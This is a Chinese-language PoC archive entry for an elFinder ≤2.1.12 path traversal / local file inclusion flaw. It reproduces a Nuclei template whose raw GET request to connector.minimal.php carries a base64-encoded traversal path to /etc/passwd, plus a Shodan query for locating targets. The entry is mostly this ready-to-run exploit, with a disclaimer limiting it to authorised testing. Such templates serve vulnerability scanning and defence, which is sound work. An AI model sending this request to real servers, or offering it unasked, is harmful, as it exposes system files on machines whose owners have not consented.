---
title: 'elFinder-path-traversal: elFinder <=2.1.12 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: std42
product: elFinder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/elFinder-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/7y1VDjpeiWCE9SAtrTo_spQ-mVPdvkIvjd0We9Pi7RoUZ9N02KyVw36BJDL2NUWXdBxQPW4VKQn348l_YC0C2_4QlErZyzaS0BCIQLXsyK5CjEyuBA
references:
- https://synacktiv.com/publications/elfinder-the-story-of-a-repwning
- https://github.com/Studio-42/elFinder/security/advisories/GHSA-wm5g-p99q-66g4
- https://www.miggo.io/vulnerability-database/cve/CVE-2022-26960
- https://nvd.nist.gov/vuln/detail/CVE-2022-26960
- https://www.cvedetails.com/cve/CVE-2023-35840/
- https://pentest-tools.com/vulnerabilities-exploits/elfinder-2160-local-file-inclusion_1611
- https://0xss0rz.gitbook.io/0xss0rz/pentest/public-exploit/elfinder
- https://dariusfreamon.wordpress.com/2023/07/13/studio-42-elfinder-elfinder-php-connector-minimal-php-target-parameter-path-traversal-remote-file-disclosure/
---

# elFinder-path-traversal: elFinder <=2.1.12 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7y1VDjpeiWCE9SAtrTo_spQ-mVPdvkIvjd0We9Pi7RoUZ9N02KyVw36BJDL2NUWXdBxQPW4VKQn348l_YC0C2_4QlErZyzaS0BCIQLXsyK5CjEyuBA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：elFinder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

elFinder through 2.1.12 is vulnerable to local file inclusion via Connector.minimal.php in std42. This allows unauthenticated remote attackers to read, write, and browse files outside the configured document root. This is due to improper handling of absolute file paths.

## PoC

```yaml
id: elFinder-path-traversal

info:
  name: elFinder  <=2.1.12 - Local File Inclusion
  author: ritikchaddha
  severity: high
  description: |
    elFinder through 2.1.12 is vulnerable to local file inclusion via Connector.minimal.php in std42. This allows unauthenticated remote attackers to read, write, and browse files outside the configured document root. This is due to improper handling of absolute file paths.
  reference:
    - https://www.synacktiv.com/publications/elfinder-the-story-of-a-repwning.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:std42:elfinder:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"elfinder"
    product: elfinder
    vendor: std42
  tags: lfi,elfinder,vuln

http:
  - raw:
      - |
        GET /php/connector.minimal.php?cmd=file&target=l1_Li8vLi4vLy4uLy8uLi8vLi4vLy4uLy8uLi9ldGMvcGFzc3dk&download=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 490a00463044022016922aec285a8c8884f1bfc6d7a4eff58d80af984961ebb5e74ac19b1c90678302207a440efe926f33361e883b6a79f96ad4bc5846416f80cefcf1399660b81d9e3c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_elfinder-path-traversal-elfinder-2-1-12-local-file-inclusion.yaml`](../../pocs/2025/2025_elfinder-path-traversal-elfinder-2-1-12-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/elFinder-path-traversal.yaml
- https://synacktiv.com/publications/elfinder-the-story-of-a-repwning
- https://github.com/Studio-42/elFinder/security/advisories/GHSA-wm5g-p99q-66g4
- https://www.miggo.io/vulnerability-database/cve/CVE-2022-26960
- https://nvd.nist.gov/vuln/detail/CVE-2022-26960
- https://www.cvedetails.com/cve/CVE-2023-35840/
- https://pentest-tools.com/vulnerabilities-exploits/elfinder-2160-local-file-inclusion_1611
- https://0xss0rz.gitbook.io/0xss0rz/pentest/public-exploit/elfinder
- https://dariusfreamon.wordpress.com/2023/07/13/studio-42-elfinder-elfinder-php-connector-minimal-php-target-parameter-path-traversal-remote-file-disclosure/
